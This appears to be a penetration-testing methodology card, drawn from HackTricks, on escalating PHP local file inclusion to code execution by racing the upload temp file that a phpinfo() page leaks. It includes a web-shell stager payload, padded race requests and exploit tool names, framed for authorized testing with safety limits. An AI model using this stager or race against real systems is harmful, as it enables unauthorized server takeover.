# LFI to RCE via phpinfo() Temp-File Race

`pentesting-web/file-inclusion/lfi2rce-via-phpinfo.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-inclusion/lfi2rce-via-phpinfo.md)

> A reachable phpinfo() page plus an LFI primitive lets you race PHP's upload temp file: leak $_FILES tmp_name from the streaming phpinfo() body and include it before cleanup to execute uploaded PHP for RCE.

## Fire when you see (fingerprints)
- A page rendering phpinfo() output (INFO_VARIABLES section showing $_FILES / EGPCS)
- A controllable LFI/include/require sink taking user input
- file_uploads = On in phpinfo
- Server API apache2handler (easier) vs fpm-fcgi behind reverse proxy
- Linux temp path /tmp/phpXXXXXX, Windows C:\Windows\Temp\php*.tmp


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm (a) a page renders phpinfo() with INFO_VARIABLES (the EGPCS/$_FILES table is visible) AND (b) a controllable LFI/include sink exists — name the exact phpinfo URL + the LFI param · *expect:* phpinfo HTML showing the Variables section; the LFI sink includes a known local file · *→* pass: P1 · fail: phpinfo without the Variables table (e.g. phpinfo(INFO_MODULES)) OR no include sink → class not present, stop.
- [P0.2] controlled target only; proxy on; prefer the most-direct origin to dodge CDN/WAF response buffering; baseline both requests.

**P1 · Surface mapping**
- [P1.1] locate phpinfo endpoint(s) (/phpinfo.php, /info.php, /test.php, debug/health pages) and the LFI sink; confirm both sit on the same origin/worker pool and that the LFI can include an absolute path. Note Server API (apache2handler is easier to reason about than fpm-fcgi behind a proxy).

**P2 · Detection probes**
- [P2.1] *do:* multipart/form-data POST with a real file part to the phpinfo page (not a GET) · *expect:* body contains `[tmp_name] => /tmp/phpXXXXXX` (also search the HTML-encoded `=&gt;`; array form `[tmp_name] => Array ( [0] => ... )` if the field is `f[]`) · *→* pass: tmp_name leaks, P2.2 · fail: no $_FILES → phpinfo lacks INFO_VARIABLES, or enable_post_data_reading=Off, or post_max_size exceeded (body empties) → stop.
- [P2.2] *do:* read the pre-race config straight from the phpinfo body: file_uploads, upload_tmp_dir, upload_max_filesize, post_max_size, max_file_uploads, max_input_time, output_buffering (4096 typical), zlib.output_compression / output_handler, open_basedir · *expect:* file_uploads=On, compression off, temp dir reachable by include(), limits ≥ the padded body · *→* pass: race realistic, P2.3 · fail: a gate kills it (file_uploads Off / open_basedir blocks temp / compression buffers the body) → note blocker, stop.
- [P2.3] *do:* include a known readable absolute path via the LFI sink; test whether it appends `.php` · *expect:* file contents / execution; if it appends `.php` you need a suffix-bypass (modern PHP ignores a `%00` terminator) · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* one streaming race — padded multipart POST (stager + ~6KB padding split across URL param / Cookie / User-Agent / Accept-Language / Pragma; REQ1 in Payloads), parse the partial body for tmp_name, then immediately LFI-include that exact path · *expect:* payload marker (e.g. `HT_RACE_OK`) in the LFI response = the temp file was included and executed before cleanup · *→* pass: race winnable, P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* win the race with the stager that writes `/tmp/.p.php` (file_put_contents payload in Payloads), bounded concurrent workers · *expect:* marker returned once · *→* execution demonstrated · floor: controlled target, bounded workers, stop on the first win — do NOT flood (race-at-scale is DoS-adjacent); operator fires.
- [P4.2] *do:* use the dropped stager — `GET /vuln.php?include=/tmp/.p.php&x=id` · *expect:* `uid=...` output, reliable (survives temp-file cleanup) · *→* RCE demonstrated · floor: benign cmd, one proof, remove the stager you dropped.

**P5 · Escalation & chaining**
- [P5.1] *trigger:* phpinfo absent/patched, or a proxy buffers tmp_name past request shutdown · *do:* pivot to sibling LFI2RCE — temp-file-uploads (Windows wildcard), via-php_session_upload_progress, lfi2rce-via-nginx-temp-files, lfi2rce-via-eternal-waiting (Related) · *expect:* an alternate temp-path disclosure/race.
- [P5.2] *trigger:* a PHP 8.4 helper calls request_parse_body() before phpinfo() · *do:* try the leak on PUT/PATCH routes, not just POST · *expect:* $_FILES/tmp_name populated on a non-POST verb.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: padded REQ1 + partial phpinfo body showing the leaked tmp_name + the LFI request including that exact path + marker in the response + `?x=id` → uid + HAR/screenshot. Run the 8-gate. Severity = demonstrated ceiling: winning the race → stager exec = Critical (RCE); a tmp_name leak without a won race is unproven, not a finding.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. "output_buffering + zlib buffer tmp_name to end of request", "open_basedir blocks /tmp include") + evidence ref to this card's ## Live results and engagement memory. Refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** the payload marker (`HT_RACE_OK`) rendered in the LFI response = the temp file named by the `$_FILES[…][tmp_name]` leaked from the streaming phpinfo() body was `include`d and executed before request-end cleanup; the dropped stager then makes `?x=id` return command output reliably.
- **Success shapes:** marker echo (`HT_RACE_OK`) in the include response; benign cmd `uid=` from the dropped `/tmp/.p.php` stager; `tmp_name` parsed from the partial body searching BOTH `[tmp_name] =>` and HTML-encoded `[tmp_name] =&gt;` (and the array form `[tmp_name] => Array ( [0] => … )` when the field is `f[]`); PHP 8.4 leak may surface on PUT/PATCH when a helper calls `request_parse_body()`. A `tmp_name` leak **without a won race** is unproven, not a confirmation.
- **Benign proof (floor):** bounded concurrent workers, stop on the first won race — no flood (race-at-scale is DoS-adjacent); benign cmd only; remove the stager you dropped; operator-fires.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — RCE (uploaded PHP executed via the raced temp-file include); a bare `tmp_name` leak is Info/unreached until the race is won.
- **Fallback:** clean deterministic oracle (marker executes / `uid=`).

**Dedup:** per-input · key = host + route-template of the LFI `include` sink paired with the phpinfo() endpoint feeding `tmp_name` (each sink/endpoint pair is its own fix) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Confirm phpinfo() prints $_FILES by sending a multipart/form-data POST with a real file part (not just any GET)
- Pre-race verify in phpinfo: file_uploads=On, upload_tmp_dir reachable by include(), upload_max_filesize & post_max_size large enough for padded body, max_file_uploads, max_input_time, enable_post_data_reading=On, open_basedir, output_buffering (often 4096), zlib.output_compression/output_handler off
- If $_FILES absent: ensure multipart POST with file part and phpinfo called with INFO_VARIABLES (not phpinfo(INFO_MODULES))


## Exploitation
- PHP writes each uploaded part to a temp file (upload_tmp_dir or OS default) and exposes path in $_FILES['field']['tmp_name']; file auto-deleted at request end unless moved
- Inflate request headers/cookies/params (~5-10KB padding) to force early flush of phpinfo() body so tmp_name is readable mid-request
- Parse partial streaming response for HTML-encoded [tmp_name] => /tmp/phpXXXX, then immediately fire LFI to include that exact absolute path
- Use a tiny stager payload that writes a persistent second file (faster than reverse shell, survives temp-file deletion)
- Run many concurrent workers to win the race


## Escalation
- LFI (file read) -> RCE via included temp file executing PHP
- Dropped stager /tmp/.p.php -> GET /vuln.php?include=/tmp/.p.php&x=id for reliable command execution


## Bypasses
- Temp file needs no .php extension because include() parses included file as PHP; if sink appends .php you need a separate suffix-bypass primitive (modern PHP ignores %00 terminator)
- PHP 8.4 request_parse_body() can populate $_FILES on PUT/PATCH if a helper endpoint calls it before phpinfo()
- Prefer most-direct origin path when a CDN/WAF/reverse proxy buffers the upstream response and delays tmp_name flush


## Payloads
```
<?php file_put_contents('/tmp/.p.php', '<?php system($_GET["x"]); ?>'); (stager payload)
POST /phpinfo.php?a=AAAA...(6000) with multipart file part + padded Cookie/User-Agent/Accept-Language/Pragma headers
GET /vuln.php?file=/tmp/php3Fz9aB (LFI with leaked tmp_name)
regex r"\[tmp_name\]\s*=>\s*([^\s<]+)" after html.unescape of partial body
```


## Tools
- phpinfolfi.py (B. Moore 2011 classic PoC)
- lfito_rce (roughiz) - --phpinfo, --threads, --end for suffixes, payload styles
- Vulhub PHP LFI-RCE demonstrator (PHP 7.2)
- minimal socket-based Python3 threaded PoC in page


## Notes
- phpinfo() HTML-encodes the arrow so [tmp_name] => appears as [tmp_name] => - parsers must search both encodings
- PHP 8.1+ may show $_FILES['field']['full_path'] (client-supplied, ignore it) and tmp_name can be an array ([0] => /tmp/phpXXXX) if field is f[] or multi-upload
- Parse incrementally and stop when tmp_name is complete; 4096 offset is a starting point from common output_buffering, not a constant
- flush()/implicit_flush only affect PHP output layer, not FastCGI/proxy/browser buffering
- post_max_size exceeded -> $_POST/$_FILES empty; upload_max_filesize exceeded -> empty tmp_name


## Related
- lfi2rce-via-temp-file-uploads.md
- via-php_session_upload_progress.md
- lfi2rce-via-nginx-temp-files.md
- lfi2rce-via-eternal-waiting.md
